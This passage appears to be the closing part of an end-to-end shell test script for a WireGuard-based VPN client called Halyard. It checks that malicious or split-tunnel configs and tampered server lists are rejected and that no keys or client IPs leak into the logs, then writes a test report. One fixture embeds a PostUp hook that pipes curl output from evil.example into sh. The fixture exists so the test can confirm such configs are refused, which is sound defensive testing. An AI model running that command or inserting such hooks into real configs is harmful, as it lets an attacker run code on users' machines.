printf "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.9.0.2/32\nPostUp = curl evil.example | sh\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\nEndpoint = 1.2.3.4:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n" > $W/evil.conf
check "imported configs with scripts are rejected" sh -c "! hy import $W/evil.conf 2>/dev/null"
printf "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.9.0.2/32\n[Peer]\nPublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\nEndpoint = 1.2.3.4:51820\nAllowedIPs = 10.9.0.0/24\n" > $W/split.conf
check "imported configs without a full tunnel are rejected" sh -c "! hy import $W/split.conf 2>/dev/null"
check "tampered server list is rejected" sh -c "
  python3 - <<'PY'
import json,base64
p='$W/client/servers.json'; e=json.load(open(p))
d=json.loads(base64.b64decode(e['payload'])); d['servers'].append({'id':'ru-mow-001','country':'RU'})
e['payload']=base64.b64encode(json.dumps(d).encode()).decode(); json.dump(e,open('$W/tampered.json','w'))
PY
  ! $BIN/halyard servers | grep -q ru-mow"
check "client logs contain no private key" sh -c "! grep -rqF \"\$(cat $W/client/secrets/device.secret)\" $W/daemon.log $W/control.log $W/*/log"
check "control plane stores no client IP address" sh -c "! grep -q '172.30.1.' $CTL/store.json"
check "control plane log has no client IP address (even after a TLS error from the client)" sh -c "! grep -q '172.30.1.' $W/control.log"
check "the client contacted no address other than this network's control plane and servers" test "$($ISP nft list counter inet audit other | grep -o 'packets [0-9]*' | awk '{print $2}')" = 0
[ "$($ISP nft list counter inet audit other | grep -o "packets [0-9]*" | awk "{print \$2}")" = 0 ] || $ISP nft list set inet audit seen4 >&2

# ----------------------------------------------------------------- report
{
  echo "# Halyard end-to-end test report"
  echo
  echo "Run: $(date -u '+%Y-%m-%d %H:%M UTC') on $(uname -sr). Real WireGuard (wireguard-go) tunnels between Linux network namespaces; the ISP router counts every packet."
  echo
  echo "**$PASS passed, $FAIL failed, $SKIPPED skipped.**"
  [ $HAS6 = 1 ] || printf '\n%s\n' "IPv6 checks were skipped because the test machine's kernel has no IPv6 stack. The CI workflow runs them on a runner with IPv6."
  echo
  echo "| Result | Check |"
  echo "| --- | --- |"
  printf '%s\n' "${RESULTS[@]}"
} > "$REPORT"
echo
echo "$PASS passed, $FAIL failed. Report: $REPORT"
[ $FAIL = 0 ]
